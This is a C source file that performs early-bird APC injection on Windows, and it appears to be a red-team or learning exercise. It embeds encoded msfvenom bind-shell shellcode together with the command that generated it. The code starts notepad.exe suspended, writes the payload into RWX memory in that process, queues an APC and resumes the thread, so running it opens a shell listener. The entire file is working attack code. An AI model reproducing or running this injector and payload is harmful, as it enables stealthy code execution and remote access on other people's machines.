#include <Windows.h>
#include <stdio.h>
#include <tlhelp32.h>


// implement early bird injection using APC injection technique on a newly created process in suspended mode.
#define okay(msg, ...) printf("[+] " msg "\n", ##__VA_ARGS__)
#define info(msg, ...) printf("[i] " msg "\n", ##__VA_ARGS__)
#define error(msg, ...) printf("[!] " msg "\n", ##__VA_ARGS__)

//  msfvenom -a x86 --platform Windows -p windows/shell/bind_tcp -e x86/shikata_ga_nai -b '\x00' -i 3 -f c -v shellcode
unsigned char shellcode[] =
"\xda\xc2\xba\x72\x7a\x79\xde\xd9\x74\x24\xf4\x5f\x29\xc9"
"\xb1\x67\x31\x57\x17\x03\x57\x17\x83\xb5\x7e\x9b\x2b\xe0"
"\xbc\xe1\x06\x6e\xa7\x22\x7e\xfa\x03\xbf\xde\x2b\x85\x8e"
"\xbf\x1a\x43\xe9\x3c\x0a\x73\x8a\xad\x9c\x1d\x9d\xde\xf6"
"\xa7\x30\x14\xa4\xc6\x28\xa9\x63\xc2\x76\xd9\x2c\xb5\x23"
"\x9e\xe5\x55\x73\xd0\xd7\x87\x1c\xe7\x93\x53\xfb\x60\xf8"
"\x61\xaf\x4c\x32\xa0\x6c\x60\xba\xb6\xe7\xc6\x52\x85\xde"
"\xac\xe5\x4b\x78\xab\x96\x79\xce\x28\xfe\xf7\xee\xf4\x52"
"\xf4\x89\x16\xc1\xf1\xf5\xe1\xc1\xcb\xd2\x2f\x55\x99\x0e"
"\xac\x22\x60\x2a\xab\xac\xb0\x13\x53\x84\xaf\x25\x0c\x30"
"\xca\xf0\xfc\xe8\x3f\x9b\xb9\x4f\x7a\xd0\x01\x7f\x41\x56"
"\x88\xe6\x4a\x09\x7a\x06\xc5\x4f\xb9\x5e\x8e\xf4\x58\xae"
"\x11\x28\xae\xa5\xc3\xb4\x03\xa6\xfd\x83\x58\x89\x20\x80"
"\x28\x91\x47\xfa\x46\x6a\xce\x01\x4a\x4a\xe1\x83\x3a\x0c"
"\x49\xca\xac\x0e\x82\xb9\x42\x4b\xfe\xd5\x8e\x81\x5d\xe9"
"\x7b\x4e\x8e\x2a\x68\xb5\x6e\xe2\x05\x74\x8c\x90\x59\xe4"
"\x7e\xfc\xfc\xb0\xe2\xe3\xf9\x3a\xdc\x9b\x9c\xfa\x68\xb6"
"\x2b\xc6\x4c\x5a\x10\xaa\xb3\xc8\x94\xbf\xc5\x8e\x41\xcb"
"\x77\x93\x98\x4c\x98\x2a\xc1\xe4\xa0\x43\x47\x02\xfd\x10"
"\xde\x06\xb7\xa1\x6f\x1a\x3a\x9e\x9c\xf4\xaf\x71\x19\x3d"
"\x4f\x81\x1c\xd7\xbb\x4d\xf4\x88\x93\xd5\x38\x35\xf8\x96"
"\x4b\x45\x80\x3b\xb6\x46\xbb\x85\xa4\x03\x9e\x4b\xe4\x6f"
"\xa6\x37\xb4\x30\x7f\xba\x19\x85\xd0\xce\xbc\xdc\xe0\x73"
"\x0a\x01\x8a\x4c\x13\x03\xb4\x6b\xa3\x3e\x08\xca\xbc\x13"
"\xc9\xea\x37\xe6\x91\x8b\xd2\x0f\xd8\x41\x3a\x16\x9c\x7c"
"\x38\x03\xdd\x35\x41\x3d\x62\x39\x93\xa3\xcc\xbb\x64\x03"
"\x1e\x30\xc9\x2f\x56\x06\x80\x70\xb9\x7d\x52\xda\x19\x20"
"\xae\xab\x35\x63\x79\x15\x7d\x72\x74\xf2\xe7\x98\x55\x34"
"\x95\x8e\xde\x51\x95\x4c\xcf\x22\x21\x73\xed\x25\x35\x4c"
"\x5b\x3d\xcb\xcd\xc1\xc1\x33\xf8\xc2\xc6\x31\x46\x60\x7b"
"\x1f\xca\xc2\x43\xad\x4f\xed\x3b\x23\xa1\x50\x77\x1e\xf4"
"\xdc";



BOOL CreateRemoteProcessDebug(IN LPWSTR szProcessName, OUT HANDLE* hProcess, OUT HANDLE* hThread) {
	STARTUPINFO si = { 0 };
	si.cb = sizeof(STARTUPINFO);
	PROCESS_INFORMATION pi = { 0 };
	if (!CreateProcess(szProcessName, NULL, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
		error("CreateProcess Failed With Error : %d", GetLastError());
		return FALSE;
	}
	okay("Created a new process \"%ls\" in debug mode with PID: %d, PRESS ENTER", szProcessName, pi.dwProcessId);
	getchar();
	*hProcess = pi.hProcess;
	*hThread = pi.hThread;
	return TRUE;
}

BOOL GetRemoteThreadHandle(IN HANDLE hProcess, OUT HANDLE* hThread) {
	HANDLE hSnapShot = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, NULL);
	if (hSnapShot == INVALID_HANDLE_VALUE) {
		error("CreateToolhelp32Snapshot Failed With Error : %d", GetLastError());
		return FALSE;
	}

	THREADENTRY32 Thrd = { .dwSize = sizeof(THREADENTRY32) };
	while (Thread32Next(hSnapShot, &Thrd)) {
		if (Thrd.th32OwnerProcessID == GetProcessId(hProcess)) {
			okay("Thread found with TID: %d within the targeted process, PRESS ENTER", Thrd.th32ThreadID);
			getchar();
			*hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, Thrd.th32ThreadID);
			if (*hThread == NULL) {
				error("OpenThread Failed With Error : %d", GetLastError());
				CloseHandle(hSnapShot);
				return FALSE;
			}
			CloseHandle(hSnapShot);
			return TRUE;
		}
	}
	CloseHandle(hSnapShot);
	info("No thread found for process. bad luck");
	return FALSE;
}

BOOL QueueEarlyBirdAPCInjection(IN HANDLE hProcess, IN HANDLE hThread, IN LPVOID lpPayload, IN SIZE_T dwSize) {
	LPVOID lpRemoteMem = VirtualAllocEx(hProcess, NULL, dwSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE); // RWX i know i know
	if (lpRemoteMem == NULL) {
		error("VirtualAllocEx Failed With Error : %d", GetLastError());
		return FALSE;
	}
	info("Allocated Memory in Remote Process at Address: %p, PRESS ENTER", lpRemoteMem);
	getchar();

	if (!WriteProcessMemory(hProcess, lpRemoteMem, lpPayload, dwSize, NULL)) {
		error("WriteProcessMemory Failed With Error : %d", GetLastError());
		VirtualFreeEx(hProcess, lpRemoteMem, 0, MEM_RELEASE);
		return FALSE;
	}
	info("Payload Written Successfully to Remote Process Memory at Address: %p, PRESS ENTER", lpRemoteMem);
	getchar();

	if (!QueueUserAPC((PAPCFUNC)lpRemoteMem, hThread, 0)) {
		error("QueueUserAPC Failed With Error : %d", GetLastError());
		VirtualFreeEx(hProcess, lpRemoteMem, 0, MEM_RELEASE);
		return FALSE;
	}



	okay("Payload Queued Successfully, PRESS ENTER");
	getchar();

	return TRUE;
}

int main(int argc, char** argv) {

	HANDLE hProcess = NULL;
	HANDLE hThread = NULL;

	CreateRemoteProcessDebug(L"C:\\Windows\\System32\\notepad.exe", &hProcess, &hThread);
	info("Process created in debug mode. PID: %d.  PRESS ENTER", GetProcessId(hProcess));
	getchar();

	GetRemoteThreadHandle(hProcess, &hThread);

	QueueEarlyBirdAPCInjection(hProcess, hThread, shellcode, sizeof(shellcode));

	info("APC Injection Queued. Resuming the thread to trigger the payload. PRESS ENTER");
	getchar();



	ResumeThread(hThread);
	info("Thread Resumed. Waiting for the thread to finish execution.");
	WaitForSingleObject(hThread, INFINITE);


	okay("Done! Press <Enter> to quit.");
	getchar();
	return 0;
}
